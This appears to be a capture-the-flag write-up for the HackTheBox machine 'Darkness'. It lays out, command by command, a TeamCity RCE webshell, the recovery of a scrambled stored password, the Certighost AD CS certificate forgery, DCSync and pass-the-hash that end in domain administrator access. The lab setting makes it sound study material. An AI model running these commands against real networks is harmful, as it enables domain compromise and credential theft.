---
title: "Darkness HackTheBox"
date: 2026-12-27 19:30:00 +0530
tags: [WriteUp, Darkness, HTB, Enumeration, Active Directory, TeamCity, CVE-2026-63077, CVE-2026-54121, Certighost, ADCS, PKINIT, DCSync, WinRM, Password Decryption, Privilege Escalation, Windows]
categories: [WriteUps, HackTheBox]
image:
  path: /assets/images/Darkness_HTB/preview_darkness.png
---
# Darkness HackTheBox

`Darkness` is an easy Windows domain controller. A hidden TeamCity instance behind IIS ARR is vulnerable to CVE-2026-63077 (unauthenticated RCE). Its scrambled VCS password yields `l.dustiness`, and CVE-2026-54121 (**Certighost**) then mints a certificate for `DC01$`, leading to PKINIT, DCSync and Administrator.

**Attack path:** Hidden DNS record → TeamCity RCE → scrambled VCS password → `l.dustiness` → Certighost → `DC01$` certificate → PKINIT → DCSync → Administrator.

![Darkness HackTheBox](/assets/images/Darkness_HTB/preview_darkness.png)

## Recon

Nmap showed a classic DC footprint (53, 80, 88, 135, 139/445, 389/636, 3268/3269, 5985, 9389).

```bash
nmap -sC -sV -p- --min-rate 5000 -T4 -oN nmap/darkness 10.129.7.18
sudo ntpdate 10.129.7.18
```

The domain is `DARKNESS.HTB` and the DC is `DC01`. SMB signing is required, but anonymous LDAP is allowed. `kerbrute` confirmed that `l.dustiness` is a valid user.

### The hidden DNS record

Since anonymous LDAP worked, I queried the DNS partition directly.

```bash
ldapsearch -x -H ldap://10.129.7.18 \
  -b "DC=DomainDnsZones,DC=DARKNESS,DC=HTB" \
  -s sub "(objectClass=dnsNode)" name dnsRecord
```

Among the usual records was a hidden `devops-portal.darkness.htb` entry pointing at the DC. I added it to `/etc/hosts`.

### TeamCity behind IIS ARR

`http://devops-portal.darkness.htb/` serves a TeamCity login page behind IIS ARR (`X-Powered-By: ARR/3.0`).

```bash
curl -s http://devops-portal.darkness.htb/app/rest/server/version
# TeamCity 2026.1.2 (build 222647)
```

That build is vulnerable to CVE-2026-63077.

## Foothold: CVE-2026-63077

This is an unauthenticated RCE in TeamCity's agent polling protocol. A fake agent is registered through `/app/agents/v1/register`, then an XStream gadget is sent to `/app/agents/v1/commands/error`. The public [Rapid7 PoC](https://github.com/sfewer-r7/CVE-2026-63077) uses it to drop a `.jspws` webshell into the webroot. I modified the JSP to stay on disk and read a `?c=` parameter, giving a persistent command shell.

```bash
python3 webshell.py http://devops-portal.darkness.htb
curl -s --get --data-urlencode "c=whoami" \
  http://devops-portal.darkness.htb/c153a74d8627.jspws
# darkness\svc_teamcity
```

## Enumeration as svc_teamcity

`whoami /all` shows a plain domain user with a medium-integrity token and no local admin rights. TeamCity is installed in `C:\TeamCity`, with its data in `C:\ProgramData\JetBrains\TeamCity`.

The TeamCity logs are readable by the service account and leak a superuser token. It works against the REST API via HTTP Basic auth with an empty username.

```bash
TOKEN='<SUPERUSER_TOKEN>'
curl -s -u ":$TOKEN" http://devops-portal.darkness.htb/app/rest/users
curl -s -u ":$TOKEN" http://devops-portal.darkness.htb/app/rest/vcs-roots
curl -s -u ":$TOKEN" \
  http://devops-portal.darkness.htb/app/rest/vcs-roots/id:PlatformEngineering_InfraScripts
```

`l.dustiness` is a TeamCity `SYSTEM_ADMIN`. The only VCS root points to `https://dc01.darkness.htb/platform/infra-scripts.git` as `DARKNESS\l.dustiness`, using a `secure:password` value that the API hides. I copied `C:\ProgramData\JetBrains\TeamCity\system\buildserver.data` through the webshell and extracted it:

```bash
strings buildserver.data | grep -oE 'zxx[0-9a-f]+' | sort -u
# zxx52eaeefe21fee6514a13c8559d3e28f2
python3 unscrambler.py zxx52eaeefe21fee6514a13c8559d3e28f2
# k7m3np9qx2vw
```

TeamCity's `secure:` values are only obfuscated with 3DES and a static key; [teamcity-unscrambler](https://github.com/jacksingleton/teamcity-unscrambler) reverses them. The credentials are `DARKNESS\l.dustiness:k7m3np9qx2vw`.

## Shell as l.dustiness

```bash
nxc smb 10.129.7.18 -u 'l.dustiness' -p 'k7m3np9qx2vw'
nxc winrm 10.129.7.18 -u 'l.dustiness' -p 'k7m3np9qx2vw' \
  -x 'type C:\Users\l.dustiness\Desktop\user.txt'
```

The account is in `Remote Management Users`, so WinRM returns `user.txt`, but it is still not a local administrator on DC01.

## Privilege Escalation

BloodHound showed no useful ACL paths, and Certipy found nothing under the standard ESC checks: CA `DARKNESS-CA`, 11 enabled templates. The `Machine` template (schema v1, enrollable by `Domain Computers`, SAN built from AD) is the interesting one, but the intended path is **CVE-2026-54121, Certighost**.

### CVE-2026-54121 (Certighost)

For templates that require a DNS SAN from Active Directory, the CA builds the subject by contacting the host named in the request's `cdc` attribute and resolving the identity in `rmd`. By pointing `cdc` at our own machine and running a rogue LDAP server on 389 plus a rogue SMB/LSA server on 445, authentication succeeds: SMB validates the machine account against the real DC over Netlogon, then LDAP answers the CA's lookup with the identity of `DC01$` instead of our fake computer. The CA issues a certificate whose SAN is `DC01.DARKNESS.HTB` and whose security extension carries the SID of `DC01$`.

I used [MORRIGAN-ADCS](https://github.com/araizcorp/MORRIGAN-ADCS), based on the research and PoC at [CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121).

```bash
git clone https://github.com/araizcorp/MORRIGAN-ADCS.git
cd MORRIGAN-ADCS
python3 morrigan_adcs.py \
  -d darkness.htb -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip 10.129.7.18 --listener 10.10.15.49 \
  --yes --show-secrets --debug --output-dir morrigan-evidence
```

The run created a computer account, started the rogue listeners, validated `DARKNESS\DC01$` over Netlogon, and received `CR_DISP_ISSUED`, saving the certificate to `morrigan-evidence/dc01.pfx`.

### Clock skew and PKINIT as DC01$

The tool's PKINIT step failed with `KRB_AP_ERR_SKEW` because my clock kept drifting. The certificate was already issued, so I pulled the DC time over LDAP and ran Certipy under `faketime` with `TZ=UTC`.

```bash
DC_STR=$(ldapsearch -x -H ldap://10.129.7.18 -s base -b '' currentTime \
  | awk '/currentTime:/ {print $2}' \
  | sed -E 's/^([0-9]{4})([0-9]{2})([0-9]{2})([0-9]{2})([0-9]{2})([0-9]{2}).*/\1-\2-\3 \4:\5:\6/')

TZ=UTC faketime -f "$DC_STR" certipy auth \
  -pfx morrigan-evidence/dc01.pfx \
  -dc-ip 10.129.7.18 -domain darkness.htb
```

PKINIT succeeded as `dc01$` and returned a TGT and the machine account's NT hash.

### DCSync and Root

`DC01$` has the replication rights needed for DCSync, so I dumped Administrator and used pass-the-hash over WinRM.

```bash
secretsdump.py -hashes ':<DC01_NT_HASH>' -just-dc-user Administrator \
  -dc-ip 10.129.7.18 'DARKNESS/DC01$@10.129.7.18'

nxc winrm 10.129.7.18 -u Administrator -H '<ADMIN_NT_HASH>' \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

Both flags were retrieved. The box is still active, so the flag values are omitted.

## Key takeaways

- A hidden DNS record plus an IIS reverse proxy can expose internal tooling that is unreachable from the main site.
- TeamCity's `secure:` values are only obfuscated. Reading `buildserver.data` is enough to recover VCS and deployment credentials.
- AD CS attack surface goes beyond standard ESC checks: attacker-controlled `cdc` and `rmd` attributes can trick a CA into issuing a certificate for a domain controller machine account.

Rooted!
